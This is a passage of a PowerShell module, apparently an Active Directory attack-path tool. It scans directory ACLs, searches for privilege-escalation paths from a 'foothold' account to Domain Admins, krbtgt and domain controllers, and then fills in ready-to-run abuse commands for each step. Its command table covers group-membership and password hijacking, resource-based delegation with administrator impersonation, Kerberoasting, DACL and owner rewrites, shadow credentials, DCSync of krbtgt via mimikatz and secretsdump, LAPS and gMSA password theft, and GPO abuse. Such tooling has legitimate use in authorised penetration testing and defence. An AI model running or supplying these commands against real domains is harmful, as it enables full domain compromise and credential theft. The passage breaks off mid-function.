    if ($id -match '^S-1-') {
        return [pscustomobject]@{ Filter = ('(objectSid=' + $id + ')'); Base = $null; IsDn = $false; Name = $null }
    }
    if ($id -match '^([^\\]+)\\(.+)$') {
        $domainPart = $Matches[1]
        $namePart = $Matches[2]
        $isThisDomain = (($DomainNetbios -and $domainPart -eq $DomainNetbios) -or ($DomainDns -and $domainPart -eq $DomainDns))
        if (-not $isThisDomain) {
            throw ('Principal ''{0}'' is in another domain. This tool reads one domain per run: use -Server and -Domain for that domain.' -f $Identity)
        }
        return [pscustomobject]@{
            Filter = ('(&(sAMAccountName=' + (ConvertTo-FdaLdapEscaped -String $namePart) + ')(!(objectClass=foreignSecurityPrincipal)))')
            Base   = $null
            IsDn   = $false
            Name   = $namePart
        }
    }
    if ($id -match '^([^@]+)@(.+)$') {
        if (-not ($DomainDns -and $Matches[2] -eq $DomainDns)) {
            throw ('Principal ''{0}'' is in another domain. This tool reads one domain per run: use -Server and -Domain for that domain.' -f $Identity)
        }
        return [pscustomobject]@{ Filter = ('(userPrincipalName=' + (ConvertTo-FdaLdapEscaped -String $id) + ')'); Base = $null; IsDn = $false; Name = $Matches[1] }
    }
    return [pscustomobject]@{ Filter = ('(sAMAccountName=' + (ConvertTo-FdaLdapEscaped -String $id) + ')'); Base = $null; IsDn = $false; Name = $id }
}

function Resolve-FdaPrincipal {
    <#
    .SYNOPSIS
        Finds one directory object by identity. Returns a directory object or $null.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Connection,
        [Parameter(Mandatory = $true)][string]$DefaultNc,
        [Parameter(Mandatory = $true)][string]$Identity,
        [string]$DomainDns,
        [string]$DomainNetbios,
        [string]$DomainSid,
        [string[]]$Attributes = @('distinguishedName', 'sAMAccountName', 'objectSid', 'objectClass', 'name', 'userAccountControl', 'dNSHostName')
    )
    $lookup = Get-FdaPrincipalFilter -Identity $Identity -DomainDns $DomainDns -DomainNetbios $DomainNetbios -DomainSid $DomainSid
    $baseDn = $DefaultNc
    $scope = 'Subtree'
    if ($lookup.IsDn) {
        $baseDn = $lookup.Base
        $scope = 'Base'
    }
    $rows = @(Search-FdaLdap -Connection $Connection -BaseDn $baseDn -Filter $lookup.Filter -Scope $scope -Attributes $Attributes)
    if ($rows.Count -eq 0) { return $null }

    # A bare name can match more than one object; prefer the exact sAMAccountName.
    $chosen = $rows[0]
    if ($lookup.Name -and $rows.Count -gt 1) {
        foreach ($row in $rows) {
            $sam = Get-FdaAttributeValue -DirectoryObject $row -Name 'sAMAccountName'
            if ($sam -and ([string]$sam) -eq $lookup.Name) {
                $chosen = $row
                break
            }
        }
    }
    return $chosen
}

function Get-FdaPrincipalToken {
    <#
    .SYNOPSIS
        Re-reads one object by base search, which is the only way to get the constructed tokenGroups.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Connection,
        [Parameter(Mandatory = $true)]$DirectoryObject
    )
    try {
        $rows = @(Search-FdaLdap -Connection $Connection -BaseDn $DirectoryObject.Dn -Filter '(objectClass=*)' -Scope Base -Attributes @('distinguishedName', 'sAMAccountName', 'objectSid', 'objectClass', 'name', 'tokenGroups', 'sIDHistory', 'userAccountControl', 'dNSHostName'))
        if ($rows.Count -gt 0) { return $rows[0] }
    }
    catch { }
    return $DirectoryObject
}

function Get-FdaFoothold {
    <#
    .SYNOPSIS
        The foothold principal and every SID it holds: own SID, token groups, SID history,
        Everyone and Authenticated Users.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Connection,
        [Parameter(Mandatory = $true)][string]$DefaultNc,
        [string]$DomainDns,
        [string]$DomainNetbios,
        [string]$DomainSid,
        [string]$As
    )
    $identity = $As
    if (-not $identity) {
        $identity = [System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value
    }
    if (-not $identity) { throw 'Could not determine the current identity. Pass -As <user>.' }

    $principal = Resolve-FdaPrincipal -Connection $Connection -DefaultNc $DefaultNc -Identity $identity -DomainDns $DomainDns -DomainNetbios $DomainNetbios -DomainSid $DomainSid
    if ($null -eq $principal) {
        throw ('Foothold ''{0}'' was not found in {1}. On a host that is not domain-joined, pass -Server, -Domain, -Credential and -As.' -f $identity, $DefaultNc)
    }
    $principal = Get-FdaPrincipalToken -Connection $Connection -DirectoryObject $principal
    $node = ConvertTo-FdaNode -DirectoryObject $principal
    $tokenGroups = @(Get-FdaSidList -DirectoryObject $principal -Name 'tokenGroups')
    $sidHistory = @(Get-FdaSidList -DirectoryObject $principal -Name 'sIDHistory')

    $sids = New-Object System.Collections.Generic.List[string]
    foreach ($sid in (@($node.Sid) + $tokenGroups + $sidHistory + @('S-1-1-0', 'S-1-5-11'))) {
        if ($sid -and -not $sids.Contains($sid)) { $sids.Add($sid) }
    }
    return [pscustomobject]@{ Name = $node.Name; Sid = $node.Sid; TokenGroups = $tokenGroups; SidHistory = $sidHistory; Sids = $sids.ToArray() }
}

function Get-FdaNetbiosName {
    <#
    .SYNOPSIS
        NetBIOS name of the domain, from the Partitions container. $null when not found.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Connection,
        [Parameter(Mandatory = $true)][string]$ConfigurationNc,
        [Parameter(Mandatory = $true)][string]$DomainDn
    )
    $rows = @(Search-FdaLdap -Connection $Connection -BaseDn ('CN=Partitions,' + $ConfigurationNc) -Scope OneLevel -Filter '(&(objectClass=crossRef)(nETBIOSName=*))' -Attributes @('nCName', 'nETBIOSName'))
    foreach ($row in $rows) {
        $namingContext = Get-FdaAttributeValue -DirectoryObject $row -Name 'nCName'
        if ($namingContext -and ([string]$namingContext) -eq $DomainDn) {
            $netbiosName = Get-FdaAttributeValue -DirectoryObject $row -Name 'nETBIOSName'
            if ($netbiosName) { return [string]$netbiosName }
        }
    }
    return $null
}

function New-FdaResolver {
    <#
    .SYNOPSIS
        A cached SID resolver for the path search: SID to class, name, token groups, SID history.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Connection,
        [Parameter(Mandatory = $true)][string]$DefaultNc
    )
    $cache = @{}
    $nodes = @{}
    $resolve = {
        param($sid)
        if ($cache.ContainsKey($sid)) { return $cache[$sid] }
        $info = $null
        try {
            $rows = @(Search-FdaLdap -Connection $Connection -BaseDn $DefaultNc -Filter ('(objectSid=' + $sid + ')') -Attributes @('distinguishedName', 'sAMAccountName', 'objectSid', 'objectClass', 'name', 'tokenGroups', 'sIDHistory', 'userAccountControl', 'dNSHostName'))
            if ($rows.Count -gt 0) {
                $node = ConvertTo-FdaNode -DirectoryObject $rows[0]
                if ($node.Sid -and -not $nodes.ContainsKey($node.Sid)) { $nodes[$node.Sid] = $node }
                $info = @{
                    Sid                = $sid
                    Class              = $node.Class
                    Name               = $node.Name
                    TokenGroups        = @(Get-FdaSidList -DirectoryObject $rows[0] -Name 'tokenGroups')
                    SidHistory         = @(Get-FdaSidList -DirectoryObject $rows[0] -Name 'sIDHistory')
                    IsDomainController = $node.IsDomainController
                }
            }
        }
        catch {
            $info = $null
        }
        $cache[$sid] = $info
        return $info
    }.GetNewClosure()
    return [pscustomobject]@{ Resolve = $resolve; Nodes = $nodes }
}

# =====================================================================
# Region 8: scan
# =====================================================================

function ConvertTo-FdaScanResult {
    <#
    .SYNOPSIS
        Directory objects with security descriptors become nodes plus decoded descriptors.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][AllowEmptyCollection()][object[]]$DirectoryObjects,
        [int]$Pages = 0
    )
    $nodes = New-Object System.Collections.Generic.List[object]
    $descriptors = @{}
    foreach ($directoryObject in $DirectoryObjects) {
        if ($null -eq $directoryObject) { continue }
        $node = ConvertTo-FdaNode -DirectoryObject $directoryObject
        $nodes.Add($node)
        $descriptorBytes = Get-FdaAttributeValue -DirectoryObject $directoryObject -Name 'nTSecurityDescriptor'
        if ($null -ne $descriptorBytes -and $descriptorBytes -is [byte[]]) {
            $descriptors[$node.Dn] = ConvertTo-FdaAce -SecurityDescriptor $descriptorBytes
        }
    }
    return [pscustomobject]@{ Nodes = $nodes.ToArray(); Descriptors = $descriptors; Pages = $Pages }
}

function Invoke-FdaAclScan {
    <#
    .SYNOPSIS
        One paged subtree search with the scan filter and attributes.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Connection,
        [Parameter(Mandatory = $true)][string]$SearchBase,
        [int]$DelayMs = 0
    )
    $search = Invoke-FdaSearch -Connection $Connection -BaseDn $SearchBase -Filter (Get-FdaScanFilter) -Attributes (Get-FdaScanAttributes) -Scope Subtree -PageSize 1000 -DelayMs $DelayMs
    Write-Verbose -Message ('Scanned {0} objects in {1} page(s) under {2}.' -f $search.Objects.Count, $search.Pages, $SearchBase)
    return (ConvertTo-FdaScanResult -DirectoryObjects $search.Objects -Pages $search.Pages)
}

function Resolve-FdaSidNames {
    <#
    .SYNOPSIS
        Adds a node to the index for every SID that is missing, at most 50 SIDs per search.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Connection,
        [Parameter(Mandatory = $true)][string]$DefaultNc,
        [AllowNull()][string[]]$Sids,
        [Parameter(Mandatory = $true)][hashtable]$SidIndex
    )
    $missing = New-Object System.Collections.Generic.List[string]
    $seen = @{}
    foreach ($sid in @($Sids)) {
        if ($sid -and -not $seen.ContainsKey($sid) -and -not $SidIndex.ContainsKey($sid)) {
            $seen[$sid] = $true
            $missing.Add($sid)
        }
    }
    $position = 0
    while ($position -lt $missing.Count) {
        $last = [Math]::Min($position + 49, $missing.Count - 1)
        $batch = @($missing.GetRange($position, $last - $position + 1))
        $clauses = @($batch | ForEach-Object { '(objectSid=' + $_ + ')' })
        $filter = '(|' + ($clauses -join '') + ')'
        $rows = @(Search-FdaLdap -Connection $Connection -BaseDn $DefaultNc -Filter $filter -Attributes @('distinguishedName', 'sAMAccountName', 'objectSid', 'objectClass', 'name'))
        foreach ($row in $rows) {
            $node = ConvertTo-FdaNode -DirectoryObject $row
            if ($node.Sid) { $SidIndex[$node.Sid] = $node }
        }
        $position = $last + 1
    }
    return $SidIndex
}

function Get-FdaDefaultGoals {
    <#
    .SYNOPSIS
        Default goal SIDs: Administrator, krbtgt, Domain Admins, Enterprise Admins, the domain, every DC.
    #>
    [CmdletBinding()]
    param(
        [string]$DomainSid,
        [AllowEmptyCollection()][object[]]$Nodes = @()
    )
    $goals = New-Object System.Collections.Generic.List[string]
    if ($DomainSid) {
        foreach ($rid in @(500, 502, 512, 519)) { $goals.Add(('{0}-{1}' -f $DomainSid, $rid)) }
        $goals.Add($DomainSid)
    }
    foreach ($node in $Nodes) {
        if ($null -ne $node -and $node.IsDomainController -and $node.Sid -and -not $goals.Contains($node.Sid)) { $goals.Add($node.Sid) }
    }
    return $goals.ToArray()
}

# =====================================================================
# Region 9: paths
# =====================================================================

function New-FdaHop {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$PrincipalSid,
        [Parameter(Mandatory = $true)][string]$ActorSid,
        [Parameter(Mandatory = $true)]$Edge
    )
    # PrincipalSid: the SID that holds the edge (an account, or a group the actor belongs to).
    # ActorSid: the account that can exercise it at this point of the path.
    return [pscustomobject]@{
        PrincipalSid = $PrincipalSid
        Principal    = ''
        ActorSid     = $ActorSid
        Actor        = ''
        Edge         = $Edge.Edge
        TargetSid    = $Edge.TargetSid
        Target       = ''
        TargetDn     = $Edge.TargetDn
        TargetClass  = $Edge.TargetClass
        Severity     = $Edge.Severity
        IsInherited  = $Edge.IsInherited
    }
}

function Get-FdaHopChain {
    <#
    .SYNOPSIS
        The hops that led to a SID, oldest first, by walking the parent links.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][hashtable]$Parent,
        [Parameter(Mandatory = $true)][string]$Sid
    )
    $chain = New-Object System.Collections.Generic.List[object]
    $current = $Parent[$Sid]
    $guard = 0
    while ($null -ne $current -and $guard -lt 10000) {
        $chain.Insert(0, $current)
        $current = $Parent[([string]($current.PrincipalSid))]
        $guard++
    }
    return $chain.ToArray()
}

function Find-FdaPrivilegePaths {
    <#
    .SYNOPSIS
        Breadth-first search over the edge index. Emits one shortest path per reached goal.
    .DESCRIPTION
        A group controlled gives its SID and token groups. A user, computer or gMSA controlled gives
        its SID, token groups and SID history. A goal edge on the domain object ends the search for
        that goal. Edges that only lead to credentials (WriteSPN, LAPS, gMSA password, RBCD) and edges
        on OUs, GPOs and containers are reported elsewhere and are not walked here.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][hashtable]$EdgeIndex,
        [Parameter(Mandatory = $true)][AllowEmptyCollection()][string[]]$StartSids,
        [Parameter(Mandatory = $true)][AllowEmptyCollection()][string[]]$GoalSids,
        [Parameter(Mandatory = $true)][scriptblock]$ResolvePrincipal,
        [int]$MaxDepth = 10
    )
    $controlEdges = @{
        group     = @('GenericAll', 'AddMember', 'GenericWrite', 'WriteDacl', 'WriteOwner', 'Owns')
        principal = @('GenericAll', 'GenericWrite', 'WriteDacl', 'WriteOwner', 'Owns', 'ForceChangePassword', 'AddKeyCredential')
        domain    = @('DCSync', 'GenericAll', 'WriteDacl', 'WriteOwner', 'Owns')
    }
    $held = @{}
    $parent = @{}
    $depth = @{}
    $actor = @{}
    $found = @{}
    $goalSet = @{}
    foreach ($goalSid in $GoalSids) { if ($goalSid) { $goalSet[$goalSid] = $true } }
    $paths = New-Object System.Collections.Generic.List[object]
    $queue = New-Object System.Collections.Queue
    $startActor = $null
    if ($StartSids.Count -gt 0) { $startActor = $StartSids[0] }

    # The foothold's SIDs already include its transitive group membership.
    foreach ($sid in $StartSids) {
        if (-not $sid -or $held.ContainsKey($sid)) { continue }
        $held[$sid] = $true
        $parent[$sid] = $null
        $depth[$sid] = 0
        $actor[$sid] = $startActor
        $queue.Enqueue($sid)
        if ($goalSet.ContainsKey($sid) -and -not $found.ContainsKey($sid)) {
            $found[$sid] = $true
            $paths.Add([pscustomobject]@{ GoalSid = $sid; Goal = ''; Hops = @() })
        }
    }

    while ($queue.Count -gt 0) {
        $sid = [string]$queue.Dequeue()
        if (-not $EdgeIndex.ContainsKey($sid)) { continue }
        foreach ($edge in $EdgeIndex[$sid]) {
            $kind = $null
            switch ($edge.TargetClass) {
                'group'    { $kind = 'group' }
                'user'     { $kind = 'principal' }
                'computer' { $kind = 'principal' }
                'gmsa'     { $kind = 'principal' }
                'domain'   { $kind = 'domain' }
                default    { $kind = $null }
            }
            if (-not $kind) { continue }
            if ($controlEdges[$kind] -notcontains $edge.Edge) { continue }

            $targetSid = [string]$edge.TargetSid
            if ($kind -eq 'domain') {
                if ($goalSet.ContainsKey($targetSid) -and -not $found.ContainsKey($targetSid)) {
                    $found[$targetSid] = $true
                    $chain = @(Get-FdaHopChain -Parent $parent -Sid $sid) + @(New-FdaHop -PrincipalSid $sid -ActorSid ([string]$actor[$sid]) -Edge $edge)
                    $paths.Add([pscustomobject]@{ GoalSid = $targetSid; Goal = ''; Hops = @($chain) })
                }
                continue
            }

            $nextDepth = ([int]$depth[$sid]) + 1
            if ($nextDepth -gt $MaxDepth) { continue }

            $hop = New-FdaHop -PrincipalSid $sid -ActorSid ([string]$actor[$sid]) -Edge $edge
            $info = & $ResolvePrincipal $targetSid
            $gain = New-Object System.Collections.Generic.List[string]
            $gain.Add($targetSid)
            if ($null -ne $info) {
                foreach ($groupSid in @($info.TokenGroups)) { if ($groupSid) { $gain.Add([string]$groupSid) } }
                foreach ($historySid in @($info.SidHistory)) { if ($historySid) { $gain.Add([string]$historySid) } }
            }
            # Controlling a group keeps the current actor (it joins the group); controlling a principal makes that principal the actor.
            $nextActor = [string]$actor[$sid]
            if ($kind -eq 'principal') { $nextActor = $targetSid }

            foreach ($gainedSid in $gain) {
                if ($held.ContainsKey($gainedSid)) { continue }
                $held[$gainedSid] = $true
                $parent[$gainedSid] = $hop
                $depth[$gainedSid] = $nextDepth
                $actor[$gainedSid] = $nextActor
                $queue.Enqueue($gainedSid)
                if ($goalSet.ContainsKey($gainedSid) -and -not $found.ContainsKey($gainedSid)) {
                    $found[$gainedSid] = $true
                    $chain = @(Get-FdaHopChain -Parent $parent -Sid $gainedSid)
                    $paths.Add([pscustomobject]@{ GoalSid = $gainedSid; Goal = ''; Hops = @($chain) })
                }
            }
        }
    }
    return $paths.ToArray()
}

# =====================================================================
# Region 10: abuse commands
# =====================================================================

function Get-FdaAbuseTable {
    <#
    .SYNOPSIS
        The abuse commands, as data. {token} is filled from context; <Token> is left for the operator.
    #>
    [CmdletBinding()]
    param()
    return @{
        GroupWrite = @{
            Native    = @'
net group "{targetName}" {trusteeSam} /add /domain
'@
            PowerView = @'
Add-DomainGroupMember -Identity '{targetName}' -Members '{trusteeSam}'
'@
            Impacket  = @'
net.py '{domain}/{trusteeSam}:<password>@{dc}' rpc group addmembers "{targetName}" {trusteeSam}
'@
        }
        UserWrite = @{
            Native    = @'
net user {targetSam} '<NewPass!>' /domain
'@
            PowerView = @'
Set-DomainUserPassword -Identity '{targetSam}' -AccountPassword (Read-Host -AsSecureString 'New password')
'@
            Impacket  = @'
net.py '{domain}/{trusteeSam}:<password>@{dc}' rpc password {targetSam} '<NewPass!>'
'@
        }
        ComputerWrite = @{
            Native    = @'
# write any attribute on the computer: msDS-AllowedToActOnBehalfOfOtherIdentity (RBCD, see AddAllowedToAct), dNSHostName, the LAPS attributes
'@
            PowerView = @'
Set-DomainObject -Identity '{targetSam}' -Set @{'msDS-AllowedToActOnBehalfOfOtherIdentity'='<BLOB>'}   # then Rubeus s4u
'@
            Impacket  = @'
rbcd.py -action write -target-computer {targetSam} -delegate-from '<COMPUTER$>' -dc-ip {dc} '{domain}/{trusteeSam}:<password>'
getST.py -spn 'cifs/{targetDns}' -impersonate administrator -dc-ip {dc} '{domain}/<COMPUTER$>:<hash>'
'@
        }
        GmsaWrite = @{
            Native    = @'
# add yourself to msDS-GroupMSAMembership, then: Get-ADServiceAccount -Identity {targetSam} -Properties msDS-ManagedPassword   # LDAPS required
'@
            PowerView = @'
Set-DomainObject -Identity '{targetSam}' -Set @{'msDS-GroupMSAMembership'='<your security descriptor blob>'}
'@
            Impacket  = @'
nxc ldap {dc} -u '{trusteeSam}' -p '<password>' --gmsa   # after adding yourself to msDS-GroupMSAMembership
'@
        }
        WriteSPN = @{
            Native    = @'
setspn -U {targetSam} -S FDA/{targetSam}
# then request the TGS and crack it: Rubeus kerberoast /user:{targetSam}
'@
            PowerView = @'
Set-DomainObject -Identity '{targetSam}' -Set @{servicePrincipalName='FDA/{targetSam}'}
'@
            Impacket  = @'
GetUserSPNs.py '{domain}/{trusteeSam}:<password>' -dc-ip {dc} -request-user {targetSam} -request
'@
        }
        WriteDacl = @{
            Native    = @'
$o = [ADSI]'LDAP://{targetDn}'; $acl = $o.psbase.ObjectSecurity
$acl.AddAccessRule((New-Object System.DirectoryServices.ActiveDirectoryAccessRule((New-Object System.Security.Principal.NTAccount('{domainNb}\{trusteeSam}')), 'GenericAll', 'Allow'))); $o.psbase.ObjectSecurity = $acl; $o.CommitChanges()
'@
            PowerView = @'
Add-DomainObjectAcl -TargetIdentity '{targetName}' -Rights All -PrincipalIdentity '{trusteeSam}'
'@
            Impacket  = @'
dacledit.py -action write -target '{targetDn}' -principal {trusteeSam} -rights FullControl -ace-type allowed -dc-ip {dc} '{domain}/{trusteeSam}:<password>'
'@
        }
        TakeOwnership = @{
            Native    = @'
$o = [ADSI]'LDAP://{targetDn}'; $acl = $o.psbase.ObjectSecurity
$acl.SetOwner((New-Object System.Security.Principal.NTAccount('{domainNb}\{trusteeSam}'))); $o.psbase.ObjectSecurity = $acl; $o.CommitChanges()
'@
            PowerView = @'
Set-DomainObjectOwner -Identity '{targetName}' -OwnerIdentity '{trusteeSam}'
'@
            Impacket  = @'
owneredit.py -action write -new-owner {trusteeSam} -target '{targetDn}' -dc-ip {dc} '{domain}/{trusteeSam}:<password>'
'@
        }
        OwnsNote = @{
            Native    = @'
# already the owner: owners can rewrite the DACL. Grant yourself GenericAll with the WriteDacl command.
'@
            PowerView = @'
# already the owner: grant yourself GenericAll with the WriteDacl command.
'@
            Impacket  = @'
# already the owner: grant yourself GenericAll with the WriteDacl command.
'@
        }
        AddKeyCredential = @{
            Native    = @'
# no native primitive. Use Certipy (Linux) or PowerView with a blob from Whisker or pyWhisker (Windows).
'@
            PowerView = @'
Set-DomainObject -Identity '{targetSam}' -Set @{'msDS-KeyCredentialLink'='<KEYCREDENTIAL-BLOB>'}
'@
            Impacket  = @'
certipy shadow auto -account {targetSam} -dc-ip {dc} '{domain}/{trusteeSam}:<password>'
'@
        }
        AddAllowedToAct = @{
            Native    = @'
# needs a security-descriptor blob and a computer account you control (check ms-DS-MachineAccountQuota). Use PowerView or Impacket.
'@
            PowerView = @'
Set-DomainObject -Identity '{targetSam}' -Set @{'msDS-AllowedToActOnBehalfOfOtherIdentity'='<BLOB>'}   # then Rubeus s4u
'@
            Impacket  = @'
rbcd.py -action write -target-computer {targetSam} -delegate-from '<COMPUTER$>' -dc-ip {dc} '{domain}/{trusteeSam}:<password>'
getST.py -spn 'cifs/{targetDns}' -impersonate administrator -dc-ip {dc} '{domain}/<COMPUTER$>:<hash>'
'@
        }
        DCSync = @{
            Native    = @'
mimikatz # lsadump::dcsync /domain:{domain} /user:krbtgt
'@
            PowerView = @'
Invoke-DCSync
'@
            Impacket  = @'
secretsdump.py '{domain}/{trusteeSam}:<password>' -dc-ip {dc} -just-dc-user krbtgt
'@
        }
        DCSyncHalf = @{
            Native    = @'
# only half of DCSync is held. The missing right can be granted once the domain DACL can be written (see WriteDacl).
'@
            PowerView = @'
Add-DomainObjectAcl -TargetIdentity 'Domain' -Rights DCSync -PrincipalIdentity '{trusteeSam}'   # only once the DACL can be written
'@
            Impacket  = @'
dacledit.py -action write -rights DCSync -principal {trusteeSam} -target-dn '{targetDn}' -dc-ip {dc} '{domain}/{trusteeSam}:<password>'   # only once the DACL can be written
'@
        }
        ReadLAPS = @{
            Native    = @'
Get-LapsADPassword -Identity {targetSam} -AsPlainText   # Windows LAPS module
# legacy LAPS: (Get-ADComputer {targetSam} -Properties ms-Mcs-AdmPwd).'ms-Mcs-AdmPwd'
'@
            PowerView = @'
Get-DomainObject -Identity '{targetSam}' -Properties ms-Mcs-AdmPwd,msLAPS-Password
'@
            Impacket  = @'
nxc ldap {dc} -u '{trusteeSam}' -p '<password>' --laps
'@
        }
        ReadGMSA = @{
            Native    = @'
Get-ADServiceAccount -Identity {targetSam} -Properties msDS-ManagedPassword   # LDAPS required
'@
            PowerView = @'
Get-DomainObject -Identity '{targetSam}' -Properties msDS-ManagedPassword   # LDAPS required
'@
            Impacket  = @'
nxc ldap {dc} -u '{trusteeSam}' -p '<password>' --gmsa
'@
        }
        GpoFamily = @{
            Native    = @'
New-GPLink -Guid {gpoGuid} -Target '{targetDn}' -LinkEnabled Yes   # a GPO you control
# then edit the GPO: SharpGPOAbuse (Windows) or pyGPOAbuse (Linux)
'@
            PowerView = @'
New-GPOImmediateTask -TaskName FDA -GPOName '{gpoName}' -ScriptPath '\\<host>\share\task.bat'
'@
            Impacket  = @'
pygpoabuse.py -gpo-id {gpoGuid} -dc-ip {dc} '{domain}/{trusteeSam}:<password>'
'@
        }
    }
}

function Get-FdaAbuseFamily {
    <#
    .SYNOPSIS
        Maps an edge on a target class to the abuse families that apply.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$Edge,
        [AllowNull()][string]$TargetClass
    )
    $families = New-Object System.Collections.Generic.List[string]
    $isGpoTarget = ($TargetClass -eq 'ou' -or $TargetClass -eq 'domain' -or $TargetClass -eq 'gpo' -or $TargetClass -eq 'container')
    switch ($Edge) {
        'AddMember'                    { $families.Add('GroupWrite') }
        'ForceChangePassword'          { $families.Add('UserWrite') }
        'WriteSPN'                     { $families.Add('WriteSPN') }
        'WriteDacl'                    { $families.Add('WriteDacl'); if ($isGpoTarget) { $families.Add('GpoFamily') } }
        'WriteOwner'                   { $families.Add('TakeOwnership') }
        'Owns'                         { $families.Add('OwnsNote'); $families.Add('WriteDacl') }
        'AddKeyCredential'             { $families.Add('AddKeyCredential') }
        'AddAllowedToAct'              { $families.Add('AddAllowedToAct') }
        'DCSync'                       { $families.Add('DCSync') }
        'DS-Replication-Get-Changes'   { $families.Add('DCSyncHalf') }
        'DS-Replication-Get-Changes-All' { $families.Add('DCSyncHalf') }
        'ReadLAPSPassword'             { $families.Add('ReadLAPS') }
        'ReadGMSAPassword'             { $families.Add('ReadGMSA') }
        'WriteGPLink'                  { $families.Add('GpoFamily') }
        'WriteGPCFileSysPath'          { $families.Add('GpoFamily') }
        'GenericWrite' {
            switch ($TargetClass) {
                'group'    { $families.Add('GroupWrite') }
                'user'     { $families.Add('UserWrite') }
                'computer' { $families.Add('ComputerWrite') }
                'gmsa'     { $families.Add('GmsaWrite') }
                default    { }
            }
        }
        'GenericAll' {
            switch ($TargetClass) {
                'group'    { $families.Add('GroupWrite') }
                'user'     { $families.Add('UserWrite') }
                'computer' { $families.Add('ComputerWrite') }
                'gmsa'     { $families.Add('GmsaWrite') }
                default    { if ($isGpoTarget) { $families.Add('GpoFamily') } }
            }
        }
        default { }
    }
    return $families.ToArray()
}

function Expand-FdaTemplate {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$Template,
        [Parameter(Mandatory = $true)][hashtable]$Context
    )
    $result = $Template
    foreach ($key in @($Context.Keys)) {
        $value = $Context[$key]
        if ($null -eq $value -or ([string]$value) -eq '') { $value = '<' + ([string]$key).ToUpperInvariant() + '>' }
        $result = $result.Replace(('{' + [string]$key + '}'), [string]$value)
    }
    return $result
}

function New-FdaAbuseContext {
    <#
    .SYNOPSIS
        The values a command template needs for one edge or hop.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$TargetSid,
        [Parameter(Mandatory = $true)][string]$TrusteeSid,
        [AllowEmptyString()][string]$TargetDn,
        [AllowNull()][string]$TargetClass,
        [Parameter(Mandatory = $true)]$Result,
        [Parameter(Mandatory = $true)][string]$Server,
        [Parameter(Mandatory = $true)][string]$Domain,
        [string]$DomainNetbios
    )
    $targetNode = $null
    if ($Result.SidIndex.ContainsKey($TargetSid)) { $targetNode = $Result.SidIndex[$TargetSid] }
    $trusteeNode = $null
    if ($Result.SidIndex.ContainsKey($TrusteeSid)) { $trusteeNode = $Result.SidIndex[$TrusteeSid] }

    # The account that acts: the controlled principal when it is an account, else the foothold.
    $actingName = ''
    if ($null -ne $Result.Foothold) { $actingName = [string]$Result.Foothold.Name }
    if ($null -ne $trusteeNode -and ($trusteeNode.Class -eq 'user' -or $trusteeNode.Class -eq 'computer' -or $trusteeNode.Class -eq 'gmsa')) {
        $actingName = [string]$trusteeNode.Name
    }

    $targetName = ''
    $targetDns = $null
    $gpoName = $null
    $gpoGuid = $null
    $gpoPath = $null
    if ($null -ne $targetNode) {
        $targetName = [string]$targetNode.Name
        $targetDns = $targetNode.DnsHost
        $gpoName = $targetNode.DisplayName
        $gpoGuid = $targetNode.GpoGuid
        $gpoPath = $targetNode.GpcFileSysPath
    }

    return @{
        trusteeSam  = $actingName
        targetName  = $targetName
        targetSam   = $targetName
        targetDn    = $TargetDn
        targetDns   = $targetDns
        dc          = $Server
        domain      = $Domain
        domainNb    = $DomainNetbios
        gpoName     = $gpoName
        gpoGuid     = $gpoGuid
        gpoPath     = $gpoPath
        TargetClass = $TargetClass
    }
}

function Get-FdaAbuseCommand {
    <#
    .SYNOPSIS
        The abuse commands for one edge. With -Toolkit All each line is tagged with its toolset.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][string]$Edge,
        [AllowNull()][string]$TargetClass,
        [Parameter(Mandatory = $true)][ValidateSet('Native', 'PowerView', 'Impacket', 'All')][string]$Toolkit,
        [Parameter(Mandatory = $true)][hashtable]$Context
    )
    $table = Get-FdaAbuseTable
    $families = Get-FdaAbuseFamily -Edge $Edge -TargetClass $TargetClass
    $toolkits = @($Toolkit)
    if ($Toolkit -eq 'All') { $toolkits = @('Native', 'PowerView', 'Impacket') }
    $lines = New-Object System.Collections.Generic.List[string]
    foreach ($name in $toolkits) {
        foreach ($family in $families) {
            if (-not $table.ContainsKey($family)) { continue }
            $template = $table[$family][$name]
            $first = $true
            foreach ($rawLine in @(([string]$template) -split '\r?\n')) {
                $text = $rawLine.Trim()
                if (-not $text) { continue }
                $text = Expand-FdaTemplate -Template $text -Context $Context
                if ($Toolkit -eq 'All' -and $first) {
                    $text = ('[' + $name + '] ' + $text)
                    $first = $false
                }
                $lines.Add($text)
            }
        }
    }
    return $lines.ToArray()
}

# =====================================================================
# Region 11: reporting
# =====================================================================

function Format-FdaCell {
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)][AllowEmptyString()][string]$Text,
        [Parameter(Mandatory = $true)][int]$Width
    )
    if ($Text.Length -gt $Width) { return ($Text.Substring(0, $Width - 1) + '~') }
    return ($Text.PadRight($Width))
}

function Format-FdaNodeLabel {
    <#
    .SYNOPSIS
        A display label for a node: NETBIOS\name for accounts and groups, tagged names for the rest.
    #>
    [CmdletBinding()]
    param(
        [Parameter(Mandatory = $true)]$Node,
        [string]$DomainNetbios,
        [switch]$WithClass
    )
    $label = $null
    $isPrincipal = ($Node.Class -eq 'group' -or $Node.Class -eq 'user' -or $Node.Class -eq 'computer' -or $Node.Class -eq 'gmsa')
    switch ($Node.Class) {
        'domain'    { $label = ('{0} (domain object)' -f $Node.Name) }
        'ou'        { $label = ('OU: {0}' -f $Node.Name) }
        'gpo'       {
            $display = $Node.DisplayName
            if (-not $display) { $display = $Node.Name }
            $label = ('GPO: {0}' -f $display)
        }
        'container' { $label = ('container: {0}' -f $Node.Name) }
        default     {
